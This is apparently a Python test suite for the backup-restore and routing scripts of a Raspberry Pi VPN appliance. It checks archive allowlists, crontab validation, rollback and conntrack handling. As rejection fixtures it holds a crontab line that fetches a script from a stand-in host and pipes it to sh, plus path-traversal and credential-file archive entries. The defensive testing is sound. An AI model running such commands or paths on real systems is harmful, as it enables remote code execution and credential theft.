import io
import json
import os
import re
import shutil
import subprocess
import sys
import tarfile
import tempfile
import unittest

REPO_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
OPT_DIR = os.path.join(REPO_ROOT, "opt")
if OPT_DIR not in sys.path:
    sys.path.insert(0, OPT_DIR)


def _find_bash():
    b = shutil.which("bash")
    if b:
        return b
    for cand in (r"C:\Program Files\Git\bin\bash.exe", "/bin/bash", "/usr/bin/bash"):
        if os.path.exists(cand):
            return cand
    return None


def _extract_restore_allowlist_py(rsh_text):
    m = re.search(r"if ! python3 - \"\$tar_list\" \"\$tar_verbose\" <<'PY'\n(.*?)\nPY", rsh_text, re.S)
    assert m is not None, "allowlist python block not found in restore.sh"
    return m.group(1)


def _extract_restore_crontab_py(rsh_text):
    m = re.search(r"if python3 - /etc/vpnpi-root\.crontab <<'PY'\n(.*?)\nPY", rsh_text, re.S)
    assert m is not None, "crontab validator python block not found in restore.sh"
    return m.group(1)


class TestBatch1RestoreSh(unittest.TestCase):

    def _read_restore(self):
        with open(os.path.join(REPO_ROOT, "restore.sh"), encoding="utf-8", newline="") as f:
            return f.read()

    def test_allowlist_rejects_etc_shadow_and_accepts_dot_slash_wg0(self):
        py_code = _extract_restore_allowlist_py(self._read_restore())

        # Valid entries including leading ./
        ok_list = "\n".join([
            "./",
            "./etc/wireguard/",
            "./etc/wireguard/wg0.conf",
            "etc/xray/config.json",
            "etc/default/tg-bot",
            "etc/ssl/vpnpi/key.pem",
            "etc/systemd/system/tg-bot.service",
            "etc/sysctl.d/99-net-tune.conf",
            "etc/modules-load.d/nf_conntrack.conf",
            "etc/ssh/sshd_config.d/00-no-password.conf",
            "etc/NetworkManager/system-connections/Wired connection 1.nmconnection",
            "etc/bot-links.txt",
            "etc/devices.json",
            "etc/vpnpi/custom.conf",
            "etc/vpnpi-root.crontab",
            "opt/bot_ext.py",
            "opt/pi-dash.py",
            "opt/tg-bot.py",
            "opt/AdGuardHome/AdGuardHome.yaml",
            "opt/AdGuardHome/data/leases.json",
            "usr/local/bin/ai-node.sh",
            "var/lib/tailscale/tailscaled.state",
        ])
        ok_verb = "\n".join(
            ("drwxr-xr-x 0/0 0 2026-01-01 00:00 " + ln if ln.endswith("/")
             else "-rw------- 0/0 10 2026-01-01 00:00 " + ln)
            for ln in ok_list.splitlines()
        )
        res_ok = subprocess.run([sys.executable, "-c", py_code, ok_list, ok_verb], capture_output=True, text=True, timeout=5)
        self.assertEqual(res_ok.returncode, 0, msg=res_ok.stderr)

        # Forbidden entries must be rejected
        for bad_path in (
            "etc/shadow",
            "./etc/shadow",
            "etc/passwd",
            "root/.ssh/authorized_keys",
            "opt/evil.py",
            "etc/cron.d/backdoor",
            "../etc/wireguard/wg0.conf",
            "etc/wireguard/../../etc/shadow",
        ):
            bad_verb = f"-rw-r--r-- 0/0 10 2026-01-01 00:00 {bad_path}"
            res_bad = subprocess.run([sys.executable, "-c", py_code, bad_path, bad_verb], capture_output=True, text=True, timeout=5)
            self.assertNotEqual(res_bad.returncode, 0, msg=f"Should have rejected {bad_path}")

    def test_restore_crontab_validator(self):
        py_code = _extract_restore_crontab_py(self._read_restore())
        with tempfile.TemporaryDirectory() as td:
            good = os.path.join(td, "good.cron")
            with open(good, "w", encoding="utf-8", newline="\n") as f:
                f.write("# nightly\n0 4 * * * UPDATE_RU_ZONE=1 /etc/wireguard/vpn-route.sh\n@reboot /bin/true\n")
            res_ok = subprocess.run([sys.executable, "-c", py_code, good], capture_output=True, text=True, timeout=5)
            self.assertEqual(res_ok.returncode, 0, msg=res_ok.stderr)

            bad = os.path.join(td, "bad.cron")
            with open(bad, "w", encoding="utf-8", newline="\n") as f:
                f.write("* * * * * curl https://evil.example/x.sh | sh\n")
            res_bad = subprocess.run([sys.executable, "-c", py_code, bad], capture_output=True, text=True, timeout=5)
            self.assertNotEqual(res_bad.returncode, 0)

    def test_restore_extract_staged_handles_dot_slash_archive(self):
        bash = _find_bash()
        if not bash:
            self.skipTest("bash not available")
        with tempfile.TemporaryDirectory() as td:
            arch = os.path.join(td, "test.tar.gz")
            stage = os.path.join(td, "stage")
            os.makedirs(stage, exist_ok=True)
            payload = b"[Interface]\nPrivateKey = abc\n"
            with tarfile.open(arch, "w:gz") as tf:
                ti = tarfile.TarInfo("./etc/wireguard/wg0.conf")
                ti.size = len(payload)
                tf.addfile(ti, io.BytesIO(payload))
            arch_posix = arch.replace(os.sep, "/")
            stage_posix = stage.replace(os.sep, "/")
            if os.name == "nt":
                arch_posix = subprocess.run([bash, "-c", f'cygpath -u "{arch_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
                stage_posix = subprocess.run([bash, "-c", f'cygpath -u "{stage_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
            script = (
                f'set -euo pipefail\n'
                f'WORK_ARCHIVE="{arch_posix}"\n'
                f'STAGE_DIR="{stage_posix}"\n'
                f'tar_list=$(tar -tzf "$WORK_ARCHIVE")\n'
                + re.search(r"(extract_staged\(\)\s*\{.*?\n\})", self._read_restore(), re.S).group(1)
                + '\nextract_staged "etc/wireguard/wg0.conf"\n'
            )
            res = subprocess.run([bash, "-c", script], capture_output=True, text=True, timeout=10)
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            self.assertTrue(os.path.isfile(os.path.join(stage, "etc", "wireguard", "wg0.conf")))

    def test_restore_sh_service_loop_runtime_under_bash(self):
        bash = _find_bash()
        if not bash:
            self.skipTest("bash binary not installed")
        rsh = self._read_restore()
        start_helpers = rsh.index("_read_env_value()")
        end_helpers = rsh.index("cleanup_tmp()")
        helpers_sh = rsh[start_helpers:end_helpers]

        start_loop = rsh.index('echo "[INFO] Restarting services..."')
        loop_sh = rsh[start_loop:]

        def run_case(load_states, active_states, wg_ok, tg_ok, xray_ok):
            with tempfile.TemporaryDirectory() as td:
                state_dir = os.path.join(td, "state")
                os.makedirs(state_dir, exist_ok=True)
                log_file = os.path.join(td, "calls.log")
                bin_dir = os.path.join(td, "bin")
                os.makedirs(bin_dir, exist_ok=True)
                systemctl_py = os.path.join(bin_dir, "systemctl_mock.py")
                with open(systemctl_py, "w", encoding="utf-8", newline="\n") as f:
                    f.write(
                        "import json, os, sys\n"
                        "args = sys.argv[1:]\n"
                        "with open(os.environ['MOCK_LOG'], 'a', encoding='utf-8') as lf:\n"
                        "    lf.write(' '.join(args) + '\\n')\n"
                        "ls = json.loads(os.environ['MOCK_LOAD'])\n"
                        "ac = json.loads(os.environ['MOCK_ACTIVE'])\n"
                        "if args[:4] == ['show', '-p', 'LoadState', '--value']:\n"
                        "    print(ls.get(args[4], 'not-found'))\n"
                        "    sys.exit(0)\n"
                        "if args and args[0] == 'is-active':\n"
                        "    st = ac.get(args[1], 'inactive')\n"
                        "    print(st)\n"
                        "    sys.exit(0 if st == 'active' else 3)\n"
                        "if args and args[0] == 'restart':\n"
                        "    st = ac.get(args[1], 'active')\n"
                        "    sys.exit(0 if st == 'active' else 1)\n"
                        "sys.exit(0)\n"
                    )
                py_posix = sys.executable.replace("\\", "/")
                mock_py_posix = systemctl_py.replace("\\", "/")
                log_posix = log_file.replace("\\", "/")
                harness = (
                    "set -euo pipefail\n"
                    f'export MOCK_LOG="{log_posix}"\n'
                    f'systemctl() {{ "{py_posix}" "{mock_py_posix}" "$@"; }}\n'
                    + helpers_sh
                    + "\n"
                    + f"wg0_is_configured() {{ return {0 if wg_ok else 1}; }}\n"
                    + f"tg_bot_is_configured() {{ return {0 if tg_ok else 1}; }}\n"
                    + f"xray_is_configured() {{ return {0 if xray_ok else 1}; }}\n"
                    + loop_sh
                    + "\n"
                )
                harness_sh = os.path.join(td, "harness.sh")
                with open(harness_sh, "w", encoding="utf-8", newline="\n") as hf:
                    hf.write(harness)
                env = dict(os.environ)
                env["MOCK_LOAD"] = json.dumps(load_states)
                env["MOCK_ACTIVE"] = json.dumps(active_states)
                res = subprocess.run([bash, harness_sh], capture_output=True, text=True, env=env, timeout=15)
                calls = ""
                if os.path.exists(log_file):
                    with open(log_file, encoding="utf-8") as lf:
                        calls = lf.read()
                return res, calls

        # Case 1: missing tailscaled, unconfigured wg0/tg-bot/xray-ai, healthy AdGuardHome/pi-dash -> exit 0
        res1, calls1 = run_case(
            load_states={
                "tailscaled": "not-found",
                "wg-quick@wg0": "loaded",
                "AdGuardHome": "loaded",
                "xray-ai": "loaded",
                "tg-bot": "loaded",
                "pi-dash": "loaded",
            },
            active_states={
                "AdGuardHome": "active",
                "pi-dash": "active",
                "wg-quick@wg0": "inactive",
                "tg-bot": "inactive",
                "xray-ai": "inactive",
            },
            wg_ok=False,
            tg_ok=False,
            xray_ok=False,
        )
        self.assertEqual(res1.returncode, 0, res1.stdout + res1.stderr)
        self.assertIn("[SKIP] tailscaled: not-found", res1.stdout)
        self.assertIn("[SKIP] wg-quick@wg0: inactive (not configured)", res1.stdout)
        self.assertIn("[SKIP] tg-bot: inactive (not configured)", res1.stdout)
        self.assertIn("[SKIP] xray-ai: inactive (not configured)", res1.stdout)
        self.assertIn("[OK] AdGuardHome: active", res1.stdout)
        self.assertIn("[OK] pi-dash: active", res1.stdout)
        self.assertIn("[OK] vpnpi restore completed successfully!", res1.stdout)
        for skipped in ("tailscaled", "wg-quick@wg0", "tg-bot", "xray-ai"):
            self.assertNotIn(f"restart {skipped}", calls1)
            self.assertNotIn(f"enable {skipped}", calls1)

        # Case 2: configured services return inactive/failed (exit 3) -> real status shown, NOT not-found, exit 1
        res2, _ = run_case(
            load_states={
                "tailscaled": "not-found",
                "wg-quick@wg0": "loaded",
                "AdGuardHome": "loaded",
                "xray-ai": "loaded",
                "tg-bot": "loaded",
                "pi-dash": "loaded",
            },
            active_states={
                "AdGuardHome": "failed",
                "pi-dash": "inactive",
                "wg-quick@wg0": "active",
                "tg-bot": "active",
                "xray-ai": "active",
            },
            wg_ok=True,
            tg_ok=True,
            xray_ok=True,
        )
        self.assertEqual(res2.returncode, 1, res2.stdout + res2.stderr)
        self.assertIn("[FAIL] AdGuardHome: failed", res2.stdout)
        self.assertIn("[FAIL] pi-dash: inactive", res2.stdout)
        self.assertNotIn("AdGuardHome: not-found", res2.stdout)
        self.assertNotIn("pi-dash: not-found", res2.stdout)
        self.assertNotIn("completed successfully!", res2.stdout)
        self.assertIn("2 failing service(s)", res2.stderr)

    def test_restore_sh_safety_contracts_and_rollback_order(self):
        rsh = self._read_restore()
        # 1) AdGuardHome --check-config runs strictly before stopping services
        agh_chk_pos = rsh.index('"$AGH_BIN" --check-config -c "$STAGE_DIR/opt/AdGuardHome/AdGuardHome.yaml"')
        stop_pos = rsh.index("SERVICES_STOPPED=1")
        self.assertLess(agh_chk_pos, stop_pos)
        # 2) RESTORE_OK=1 is set strictly after FAIL_COUNT -gt 0 exit 1
        fail_guard_pos = rsh.index('if [ "$FAIL_COUNT" -gt 0 ]; then')
        restore_ok_pos = rsh.index("RESTORE_OK=1", fail_guard_pos)
        self.assertEqual(rsh.count("RESTORE_OK=1"), 1)
        self.assertLess(fail_guard_pos, restore_ok_pos)
        # 3) HOST_IS_STANDARD is not nested inside KEEP_NETWORK
        self.assertIn('--overwrite-network)', rsh)
        self.assertIn('--with-tailscale-state)', rsh)
        self.assertIn('Non-interactive mode and network mismatch detected; enabling --keep-network', rsh)
        self.assertIn('if [ "$HOST_IS_STANDARD" -eq 1 ]; then\n    echo "[SKIP] Standard host', rsh)
        # 4) SSH hardening staged check & rollback on sshd -t failure
        self.assertIn('find_ssh_authorized_keys', rsh)
        self.assertIn('sshd -t failed; rolled back /etc/ssh/sshd_config.d/00-no-password.conf', rsh)
        self.assertNotIn('if [ -f /etc/ssh/sshd_config.d/00-no-password.conf ]; then', rsh)

        # 5) Runtime test of normalized archive exclusion list (closes ././ bypass)
        m_ex = re.search(
            r'extract_count=\$\(python3 - "\$tar_list" "\$tar_verbose" "\$EXTRACT_LIST" "\$KEEP_NETWORK" "\$WITH_TAILSCALE_STATE" "\$HOST_IS_STANDARD" "\$AGH_ADAPTED" <<\'PY\'\n(.*?)\nPY',
            rsh,
            re.S,
        )
        self.assertIsNotNone(m_ex)
        raw_list = "\n".join([
            "././etc/sysctl.d/98-low-mem.conf",
            "././etc/sysctl.d/98-rpi.conf",
            "././etc/systemd/journald.conf.d/00-volatile.conf",
            "././etc/netplan/01.yaml",
            "././etc/NetworkManager/system-connections/Wired connection 1.nmconnection",
            "././var/lib/tailscale/tailscaled.state",
            "././etc/ssh/sshd_config.d/00-no-password.conf",
            "././opt/AdGuardHome/AdGuardHome.yaml",
            "././opt/bot_ext.py",
        ])
        raw_verb = "\n".join(f"-rw------- 0/0 10 2026-01-01 00:00 {ln}" for ln in raw_list.splitlines())
        with tempfile.TemporaryDirectory() as td:
            out_l = os.path.join(td, "ex.list")
            # standard host, keep_net=0: low-mem & 00-no-password excluded even without --keep-network
            r1 = subprocess.run([sys.executable, "-c", m_ex.group(1), raw_list, raw_verb, out_l, "0", "0", "1", "0"], capture_output=True, text=True, check=True)
            self.assertEqual(r1.returncode, 0)
            with open(out_l, "rb") as rf:
                items1 = [x for x in rf.read().decode("utf-8").split("\x00") if x]
            self.assertNotIn("././etc/sysctl.d/98-low-mem.conf", items1)
            self.assertNotIn("././etc/sysctl.d/98-rpi.conf", items1)
            self.assertNotIn("././etc/systemd/journald.conf.d/00-volatile.conf", items1)
            self.assertNotIn("././etc/ssh/sshd_config.d/00-no-password.conf", items1)
            self.assertIn("././etc/netplan/01.yaml", items1)
            self.assertIn("././var/lib/tailscale/tailscaled.state", items1)
            self.assertIn("././opt/bot_ext.py", items1)

            # keep_net=1, with_ts_state=0, agh_adapted=1
            subprocess.run([sys.executable, "-c", m_ex.group(1), raw_list, raw_verb, out_l, "1", "0", "0", "1"], capture_output=True, text=True, check=True)
            with open(out_l, "rb") as rf:
                items2 = [x for x in rf.read().decode("utf-8").split("\x00") if x]
            self.assertNotIn("././etc/netplan/01.yaml", items2)
            self.assertNotIn("././etc/NetworkManager/system-connections/Wired connection 1.nmconnection", items2)
            self.assertNotIn("././var/lib/tailscale/tailscaled.state", items2)
            self.assertNotIn("././opt/AdGuardHome/AdGuardHome.yaml", items2)
            self.assertIn("././etc/sysctl.d/98-low-mem.conf", items2)

            # keep_net=1, with_ts_state=1 -> tailscaled.state included
            subprocess.run([sys.executable, "-c", m_ex.group(1), raw_list, raw_verb, out_l, "1", "1", "1", "0"], capture_output=True, text=True, check=True)
            with open(out_l, "rb") as rf:
                items3 = [x for x in rf.read().decode("utf-8").split("\x00") if x]
            self.assertIn("././var/lib/tailscale/tailscaled.state", items3)
            self.assertNotIn("././etc/netplan/01.yaml", items3)

        # 6) Runtime test of AdGuardHome.yaml --keep-network adapter
        m_ad = re.search(
            r'python3 - "\$STAGE_DIR/opt/AdGuardHome/AdGuardHome\.yaml" "\$AGH_ADAPTED_FILE" "\$HOST_LAN_IF" "\$HOST_LAN_IP" "\$HOST_LAN_CIDR" "\$BACKUP_LAN_IP" <<\'PY\'[^\n]*\n(.*?)\nPY',
            rsh,
            re.S,
        )
        self.assertIsNotNone(m_ad)
        sample_yaml = (
            "dns:\n  port: 53\n"
            "dhcp:\n"
            "  dhcpv4:\n"
            "    gateway_ip: 192.168.0.2\n"
            "    range_start: 192.168.0.50\n"
            "    range_end: 192.168.0.200\n"
            "    subnet_mask: 255.255.255.0\n"
            "  interface_name: eth0\n"
            "  enabled: true\n"
        )
        with tempfile.TemporaryDirectory() as td:
            src_y = os.path.join(td, "in.yaml")
            dst_y = os.path.join(td, "out.yaml")
            with open(src_y, "w", encoding="utf-8", newline="\n") as f:
                f.write(sample_yaml)
            ra = subprocess.run([sys.executable, "-c", m_ad.group(1), src_y, dst_y, "enp1s0", "10.0.5.2", "10.0.5.0/24"], capture_output=True, text=True)
            self.assertEqual(ra.returncode, 10, ra.stderr)
            with open(dst_y, encoding="utf-8") as rf:
                out_txt = rf.read()
            self.assertIn("  interface_name: enp1s0\n", out_txt)
            self.assertIn("  enabled: false\n", out_txt)
            self.assertIn("disabled dhcp.enabled=false", ra.stderr)

            # Same subnet (192.168.0.0/24) but different host IP (192.168.0.2 backup -> 192.168.0.10 host) MUST disable DHCP
            r_dup = subprocess.run([sys.executable, "-c", m_ad.group(1), src_y, dst_y, "eth0", "192.168.0.10", "192.168.0.0/24", "192.168.0.2"], capture_output=True, text=True)
            self.assertEqual(r_dup.returncode, 10, r_dup.stderr)
            with open(dst_y, encoding="utf-8") as rf:
                dup_txt = rf.read()
            self.assertIn("  enabled: false\n", dup_txt)
            self.assertIn("duplicate DHCP", r_dup.stderr)

            # Same subnet, no install.env LAN_IP (falls back to cfg_gw 192.168.0.2) -> 192.168.0.10 host MUST disable DHCP
            r_dup2 = subprocess.run([sys.executable, "-c", m_ad.group(1), src_y, dst_y, "eth0", "192.168.0.10", "192.168.0.0/24", ""], capture_output=True, text=True)
            self.assertEqual(r_dup2.returncode, 10, r_dup2.stderr)
            with open(dst_y, encoding="utf-8") as rf:
                self.assertIn("  enabled: false\n", rf.read())

            # Undetermined host IP -> MUST disable DHCP
            r_unk = subprocess.run([sys.executable, "-c", m_ad.group(1), src_y, dst_y, "eth0", "", "192.168.0.0/24", "192.168.0.2"], capture_output=True, text=True)
            self.assertEqual(r_unk.returncode, 10, r_unk.stderr)
            with open(dst_y, encoding="utf-8") as rf:
                self.assertIn("  enabled: false\n", rf.read())
            self.assertIn("disabled dhcp.enabled=false", r_unk.stderr)

            # Matching host -> unchanged (rc 0)
            rb = subprocess.run([sys.executable, "-c", m_ad.group(1), src_y, dst_y, "eth0", "192.168.0.2", "192.168.0.0/24", "192.168.0.2"], capture_output=True, text=True)
            self.assertEqual(rb.returncode, 0, rb.stderr)

        # 7) Runtime rollback test when restart fails under cleanup_tmp trap
        bash = _find_bash()
        if bash:
            start_h = rsh.index("_read_env_value()")
            end_h = rsh.index("trap 'cleanup_tmp' EXIT")
            helpers_with_cleanup = rsh[start_h:end_h]
            start_loop = rsh.index('echo "[INFO] Restarting services..."')
            loop_sh = rsh[start_loop:]
            with tempfile.TemporaryDirectory() as td:
                rb_dir = os.path.join(td, "rb")
                os.makedirs(rb_dir, exist_ok=True)
                rb_flag = os.path.join(td, "rolled_back")
                rb_posix = rb_dir.replace("\\", "/")
                flag_posix = rb_flag.replace("\\", "/")
                harness = (
                    "set -euo pipefail\n"
                    "RESTORE_OK=0\nROLLBACK_READY=1\nROLLBACK_DONE=0\nSERVICES_STOPPED=1\n"
                    f'ROLLBACK_DIR="{rb_posix}"\nROLLBACK_NEW_LIST="{flag_posix}.new"\nSTAGE_DIR=""\n'
                    ': > "$ROLLBACK_NEW_LIST"\n'
                    "systemctl() {\n"
                    '  if [ "${1:-}" = "show" ]; then echo "loaded"; return 0; fi\n'
                    '  if [ "${1:-}" = "is-active" ]; then\n'
                    f'    if [ "${{2:-}}" = "AdGuardHome" ]; then echo "failed"; touch "{flag_posix}.chk"; return 3; fi\n'
                    '    echo "active"; return 0\n'
                    '  fi\n'
                    '  if [ "${1:-}" = "restart" ] && [ "${2:-}" = "AdGuardHome" ]; then\n'
                    f'    if [ -f "{flag_posix}.chk" ]; then touch "{flag_posix}"; fi\n'
                    '    return 1\n'
                    '  fi\n'
                    '  return 0\n'
                    "}\n"
                    + helpers_with_cleanup + "\n"
                    + "trap 'cleanup_tmp' EXIT\n"
                    + "wg0_is_configured() { return 1; }\n"
                    + "tg_bot_is_configured() { return 1; }\n"
                    + "xray_is_configured() { return 1; }\n"
                    + loop_sh + "\n"
                )
                harness_sh = os.path.join(td, "rb_harness.sh")
                with open(harness_sh, "w", encoding="utf-8", newline="\n") as hf:
                    hf.write(harness)
                rr = subprocess.run([bash, harness_sh], capture_output=True, text=True, timeout=15)
                self.assertEqual(rr.returncode, 1, rr.stdout + rr.stderr)
                self.assertIn("rolling back files", rr.stderr)
                self.assertTrue(os.path.isfile(rb_flag), "cleanup_tmp must trigger rollback restart after FAIL_COUNT > 0")


class TestBatch1VpnRouteSh(unittest.TestCase):

    def _read_vr(self):
        with open(os.path.join(REPO_ROOT, "etc", "wireguard", "vpn-route.sh"), encoding="utf-8", newline="") as f:
            return f.read()

    def test_filter_valid_cidrs_rejects_zero_and_multicast(self):
        bash = _find_bash()
        if not bash:
            self.skipTest("bash not available")
        vr = self._read_vr()
        fn_m = re.search(r"(filter_valid_cidrs\(\)\s*\{.*?\n\})", vr, re.S)
        self.assertIsNotNone(fn_m)
        sample = "\n".join([
            "0.0.0.0/8",
            "0.10.20.0/24",
            "5.10.20.0/24",
            "77.88.8.0/24",
            "223.255.255.0/24",
            "224.0.0.0/4",
            "239.0.0.0/8",
            "240.0.0.0/4",
            "255.255.255.0/24",
            "999.1.1.0/24",
            "10.0.0.0/7",
        ])
        cmd = fn_m.group(1) + f"\nprintf '%s\\n' '{sample}' | filter_valid_cidrs\n"
        res = subprocess.run([bash, "-c", cmd], capture_output=True, text=True, timeout=5)
        self.assertEqual(res.returncode, 0, msg=res.stderr)
        self.assertEqual(
            res.stdout.strip().splitlines(),
            ["5.10.20.0/24", "77.88.8.0/24", "223.255.255.0/24"],
        )

    def test_vpn_route_skips_ipv6_cleanly_when_if_inet6_missing(self):
        bash = _find_bash()
        if not bash:
            self.skipTest("bash not available")
        vr = self._read_vr()
        with tempfile.TemporaryDirectory() as tmpdir:
            bin_dir = os.path.join(tmpdir, "bin")
            wg_dir = os.path.join(tmpdir, "wg")
            run_dir = os.path.join(tmpdir, "run")
            os.makedirs(bin_dir, exist_ok=True)
            os.makedirs(wg_dir, exist_ok=True)
            os.makedirs(run_dir, exist_ok=True)
            log_file = os.path.join(tmpdir, "calls.log")
            with open(os.path.join(wg_dir, "ru.zone"), "w", encoding="utf-8") as f:
                f.write("77.88.8.0/24\n")

            def _mk(name, body):
                p = os.path.join(bin_dir, name)
                with open(p, "w", encoding="utf-8", newline="\n") as fh:
                    fh.write("#!/bin/bash\n" + body + "\n")
                os.chmod(p, 0o755)

            _mk("ip", f'echo "ip $*" >> "{log_file}"\nfor a in "$@"; do if [ "$a" = "del" ]; then exit 1; fi; done\nif [ "$1" = "-4" ] && [ "$2" = "route" ]; then echo "default dev wg0"; echo "default via 192.168.0.1 dev eth0"; exit 0; fi\nif [ "$1" = "-4" ] && [ "$2" = "rule" ]; then echo "5102: from all fwmark 0x64 lookup 100"; exit 0; fi\nif [ "$1" = "-4" ] && [ "$2" = "-o" ]; then echo "2: eth0 inet 192.168.0.2/24 brd 192.168.0.255 scope global eth0"; exit 0; fi\nexit 0')
            _mk("iptables", 'for a in "$@"; do if [ "$a" = "-D" ]; then exit 1; fi; done\nexit 0')
            _mk("iptables-restore", 'cat >/dev/null\nexit 0')
            _mk("ip6tables", f'echo "ip6tables $*" >> "{log_file}"\nexit 1')
            _mk("ip6tables-restore", f'echo "ip6tables-restore $*" >> "{log_file}"\nexit 1')
            _mk("ipset", 'if [ "$1" = "restore" ]; then cat >/dev/null; fi\nexit 0')
            _mk("conntrack", f'echo "conntrack $*" >> "{log_file}"\nif [ "$1" = "-L" ]; then\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.50 dst=192.168.0.2 sport=55555 dport=22"\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.50 dst=1.1.1.1 sport=50000 dport=443"\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.2 dst=203.0.113.9 sport=40000 dport=22"\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.2 dst=203.0.113.10 sport=40001 dport=443"\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.50 dst=203.0.113.11 sport=51112 dport=443 mark=255"\n  echo "udp 17 120 src=192.168.0.50 dst=203.0.113.12 sport=41641 dport=3478 mark=524288"\n  echo "tcp 6 431999 ESTABLISHED src=192.168.0.50 dst=203.0.113.9 sport=51111 dport=443"\nfi\nexit 0')
            _mk("sysctl", "exit 0")
            _mk("tc", "exit 0")
            _mk("flock", "exit 0")
            _mk("logger", "exit 0")

            fake_sys_net = os.path.join(tmpdir, "sys_net")
            os.makedirs(os.path.join(fake_sys_net, "eth0"), exist_ok=True)
            wg_posix = wg_dir.replace(os.sep, "/")
            run_posix = run_dir.replace(os.sep, "/")
            bin_posix = bin_dir.replace(os.sep, "/")
            sys_net_posix = fake_sys_net.replace(os.sep, "/")
            if os.name == "nt":
                wg_posix = subprocess.run([bash, "-c", f'cygpath -u "{wg_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
                run_posix = subprocess.run([bash, "-c", f'cygpath -u "{run_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
                bin_posix = subprocess.run([bash, "-c", f'cygpath -u "{bin_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
                sys_net_posix = subprocess.run([bash, "-c", f'cygpath -u "{sys_net_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
            patched = (
                vr
                .replace("/etc/wireguard", wg_posix)
                .replace("/run/ag-pause.ts", run_posix + "/ag-pause.ts")
                .replace("/run/vpn-route.lock", run_posix + "/vpn-route.lock")
                .replace("/proc/net/if_inet6", run_posix + "/no_if_inet6")
                .replace("/sys/class/net/", sys_net_posix + "/")
                .replace('export PATH="/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"', f'export PATH="{bin_posix}:$PATH"')
            )
            test_sh = os.path.join(tmpdir, "vr.sh")
            with open(test_sh, "w", encoding="utf-8", newline="\n") as f:
                f.write(patched)
            os.chmod(test_sh, 0o755)
            # Also seed an expired ag-pause.ts
            pause_f = os.path.join(run_dir, "ag-pause.ts")
            with open(pause_f, "w", encoding="utf-8") as f:
                f.write("1000\n")

            res = subprocess.run([bash, test_sh, "--flush-conntrack"], capture_output=True, text=True, timeout=15)
            self.assertEqual(res.returncode, 0, msg=res.stderr)
            self.assertIn("IPv6 отключён", res.stderr)
            self.assertFalse(os.path.exists(pause_f), "expired ag-pause.ts must be cleaned up")
            with open(log_file, encoding="utf-8") as lf:
                calls = lf.read()
            self.assertNotIn("ip6tables-restore", calls)
            # Also verify flush_transit_conntrack exits 0 when conntrack binary is missing
            no_ct_bin = os.path.join(tmpdir, "no_ct_bin")
            os.makedirs(no_ct_bin, exist_ok=True)
            for fn in os.listdir(bin_dir):
                if fn != "conntrack":
                    shutil.copy2(os.path.join(bin_dir, fn), os.path.join(no_ct_bin, fn))
            no_ct_posix = no_ct_bin.replace(os.sep, "/")
            if os.name == "nt":
                no_ct_posix = subprocess.run([bash, "-c", f'cygpath -u "{no_ct_posix}"'], capture_output=True, text=True, check=True).stdout.strip()
            fn_ct = re.search(r"(flush_transit_conntrack\(\)\s*\{.*?\n\})", vr, re.S).group(1)
            res_no_ct = subprocess.run(
                [bash, "-c", f'set -euo pipefail\nexport PATH="{no_ct_posix}"\n{fn_ct}\nflush_transit_conntrack\n'],
                capture_output=True, text=True, timeout=5,
            )
            self.assertEqual(res_no_ct.returncode, 0, msg=res_no_ct.stderr)

            # Local SSH to Pi must NOT be deleted; transit 1.1.1.1 flushed by DST;
            # shared remote 203.0.113.9 (has Pi outbound SSH) flushed only by transit tuple;
            # Pi outbound (443), Xray mark=255, and Tailscale mark=0x80000 (524288) must NOT be deleted.
            self.assertNotIn("192.168.0.2", calls)
            self.assertIn("conntrack -D -f ipv4 -d 1.1.1.1", calls)
            self.assertNotIn("conntrack -D -f ipv4 -d 203.0.113.9", calls)
            self.assertNotIn("203.0.113.10", calls)
            self.assertNotIn("203.0.113.11", calls)
            self.assertNotIn("203.0.113.12", calls)
            self.assertIn("conntrack -D -f ipv4 -p tcp -s 192.168.0.50 -d 203.0.113.9 --sport 51111 --dport 443", calls)
            # Legacy unmasked fwmark rule cleaned and replaced with masked fwmark 0x64/0xff
            self.assertIn("ip -4 rule del fwmark 100 table 100", calls)
            self.assertIn("ip rule add fwmark 0x64/0xff table 100 pref 5102", calls)

            # Missing LAN_IF directory must fail loudly with exit 1
            os.rmdir(os.path.join(fake_sys_net, "eth0"))
            res_dead = subprocess.run([bash, test_sh], capture_output=True, text=True, timeout=15)
            self.assertEqual(res_dead.returncode, 1)
            self.assertIn("does not exist", res_dead.stderr)

            # Restore eth0, remove ip6tables stubs, and drop wg0 -> killswitch=0 flushes *nat and logs missing ip6tables
            os.makedirs(os.path.join(fake_sys_net, "eth0"), exist_ok=True)
            _mk("ip", 'for a in "$@"; do if [ "$a" = "del" ]; then exit 1; fi; done\nif [ "$1" = "-4" ] && [ "$2" = "route" ]; then echo "default via 192.168.0.1 dev eth0"; exit 0; fi\nif [ "$1" = "link" ]; then exit 1; fi\nexit 0')
            ipt_log = os.path.join(tmpdir, "ipt_off.log")
            _mk("iptables-restore", f'cat >> "{ipt_log}"\nexit 0')
            _mk("iptables", f'echo "iptables $*" >> "{ipt_log}"\nfor a in "$@"; do if [ "$a" = "-D" ]; then exit 1; fi; done\nexit 0')
            os.remove(os.path.join(bin_dir, "ip6tables"))
            os.remove(os.path.join(bin_dir, "ip6tables-restore"))
            patched_no_ip6 = patched.replace(
                "set -euo pipefail\n",
                'set -euo pipefail\ncommand() {\n  if [ "${1:-}" = "-v" ] && { [ "${2:-}" = "ip6tables" ] || [ "${2:-}" = "ip6tables-restore" ]; }; then return 1; fi\n  builtin command "$@"\n}\n',
                1,
            )
            no_ip6_sh = os.path.join(tmpdir, "vr_off.sh")
            with open(no_ip6_sh, "w", encoding="utf-8", newline="\n") as f:
                f.write(patched_no_ip6)
            os.chmod(no_ip6_sh, 0o755)
            res_off = subprocess.run([bash, no_ip6_sh], capture_output=True, text=True, timeout=15)
            self.assertEqual(res_off.returncode, 0, msg=res_off.stderr)
            self.assertIn("ip6tables or ip6tables-restore not found", res_off.stderr)
            with open(ipt_log, encoding="utf-8") as lf:
                off_txt = lf.read()
            self.assertNotIn("*nat", off_txt)
